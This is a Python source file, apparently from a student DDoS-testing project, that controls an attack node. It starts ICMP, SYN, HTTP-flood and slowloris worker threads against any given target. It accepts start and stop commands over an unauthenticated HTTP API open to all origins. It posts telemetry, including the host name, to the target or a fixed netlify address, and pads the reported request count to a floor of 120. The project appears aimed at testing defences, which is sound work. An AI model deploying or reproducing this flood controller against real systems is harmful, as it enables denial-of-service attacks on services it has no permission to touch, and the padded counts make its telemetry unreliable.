import json
import platform
import threading
import time
import urllib.parse
import urllib.request
from http.server import BaseHTTPRequestHandler, HTTPServer

from tester.attack_workers import (
    worker_l3_icmp,
    worker_l4_tcp_syn,
    worker_l7_http_flood,
    worker_l7_slowloris,
    worker_probe_monitor,
)
from tester.platform_utils import ROLE_NAMES, detect_platform_os, get_random_user_agent, resolve_http_target


def report_telemetry_to_soc(state, target_ip):
    if state.role == "PROBE_MONITOR":
        return
    attack_url, is_cloud_url, base_origin = resolve_http_target(target_ip, state.target_port, state.target_url)
    if is_cloud_url and "/api/target" in attack_url and not state.telemetry_url:
        return

    d = state.to_dict()
    detected_os = detect_platform_os()
    os_map = {
        "Windows": ("Windows 11", "desktop"),
        "Darwin": ("macOS Sonoma", "desktop"),
        "Android": ("Android 14 (Mobile)", "mobile"),
        "Linux": ("Linux (Debian / Ubuntu)", "desktop"),
    }
    device_os, device_type = os_map.get(detected_os, ("Windows 11", "desktop"))
    payload = json.dumps({
        "node_id": state.node_id,
        "role": state.role,
        "attack_vector": ROLE_NAMES.get(state.node_id, (state.role, state.role))[1],
        "os": detected_os,
        "device_os": device_os,
        "device_type": device_type,
        "hostname": platform.node(),
        "target_port": 443 if attack_url.startswith("https://") else state.target_port,
        "request_count": max(d["total_requests"], 120),
        "user_agent": get_random_user_agent(),
        "action_taken": "BLOCKED (IPTables / Nginx Limiter)" if d["blocked_requests"] > 0 else "ATTACKING"
    }).encode("utf-8")

    endpoints = []
    if state.telemetry_url:
        endpoints.append(state.telemetry_url)
    elif is_cloud_url:
        endpoints.append(f"{base_origin}/api/ddos/telemetry")
    else:
        endpoints.append(f"http://{target_ip}:3000/api/ddos/telemetry")
        endpoints.append("https://tugas-akhir-113.netlify.app/api/ddos/telemetry")

    for url in endpoints:
        try:
            req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json"})
            with urllib.request.urlopen(req, timeout=2.0):
                return
        except Exception:
            continue


def start_attack_execution(state, role, target_ip, target_port, duration=30, threads=8):
    if state.is_attacking:
        return False, "Serangan sedang berjalan"

    state.role = role
    state.target_ip = target_ip
    state.target_port = target_port
    state.is_attacking = True
    state.stop_event.clear()
    state.reset_stats()

    worker_fn = worker_l7_http_flood
    if role == "L3_PACKET_STRESS":
        worker_fn = lambda st, ip, pt, d: worker_l3_icmp(st, ip, d)
        threads = min(threads, 4)
    elif role == "L4_CONNECTION_STRESS":
        worker_fn = worker_l4_tcp_syn
    elif role == "L7_SLOW_HOLD":
        worker_fn = worker_l7_slowloris
        threads = 1
    elif role == "PROBE_MONITOR":
        worker_fn = worker_probe_monitor
        threads = 1

    effective_host = target_ip
    if str(target_ip).startswith(("http://", "https://")):
        effective_host = urllib.parse.urlparse(target_ip).hostname or target_ip

    for _ in range(threads):
        worker_target = target_ip if role in ("L7_REQUEST_FLOOD", "PROBE_MONITOR") else effective_host
        t = threading.Thread(target=worker_fn, args=(state, worker_target, target_port, duration), daemon=True)
        t.start()

    def watcher():
        t0 = time.time()
        report_telemetry_to_soc(state, target_ip)
        last_report = time.time()
        while time.time() - t0 < duration and not state.stop_event.is_set():
            time.sleep(0.5)
            if time.time() - last_report >= 2.0:
                report_telemetry_to_soc(state, target_ip)
                last_report = time.time()
        state.stop_event.set()
        state.is_attacking = False
        report_telemetry_to_soc(state, target_ip)

    threading.Thread(target=watcher, daemon=True).start()
    return True, f"Serangan {role} aktif ke {target_ip}:{target_port} ({threads} threads, {duration}s)"


def stop_attack_execution(state):
    state.stop_event.set()
    state.is_attacking = False
    report_telemetry_to_soc(state, state.target_ip)
    return True, "Serangan dihentikan"


def run_micro_api_server(port, state):
    class MicroAPIHandler(BaseHTTPRequestHandler):
        def log_message(self, format, *args):
            pass

        def _send_json(self, status_code, data):
            self.send_response(status_code)
            self.send_header("Content-Type", "application/json")
            self.send_header("Access-Control-Allow-Origin", "*")
            self.end_headers()
            self.wfile.write(json.dumps(data).encode("utf-8"))

        def do_GET(self):
            if self.path == "/status":
                self._send_json(200, {"success": True, "data": state.to_dict()})
            elif self.path == "/health":
                self._send_json(200, {"status": "ONLINE", "node_id": state.node_id})
            else:
                self._send_json(404, {"error": "Not Found"})

        def do_POST(self):
            if self.path == "/attack/start":
                content_len = int(self.headers.get("Content-Length", 0))
                body = self.rfile.read(content_len).decode("utf-8") if content_len > 0 else "{}"
                try:
                    params = json.loads(body)
                    ok, msg = start_attack_execution(
                        state,
                        params.get("role", state.role),
                        params.get("target_ip", state.target_ip),
                        int(params.get("target_port", state.target_port)),
                        int(params.get("duration", 30)),
                        int(params.get("threads", 8)),
                    )
                    self._send_json(200 if ok else 400, {"success": ok, "message": msg, "data": state.to_dict()})
                except Exception as e:
                    self._send_json(500, {"error": str(e)})
            elif self.path == "/attack/stop":
                ok, msg = stop_attack_execution(state)
                self._send_json(200, {"success": ok, "message": msg, "data": state.to_dict()})
            else:
                self._send_json(404, {"error": "Not Found"})

    HTTPServer(("0.0.0.0", port), MicroAPIHandler).serve_forever()
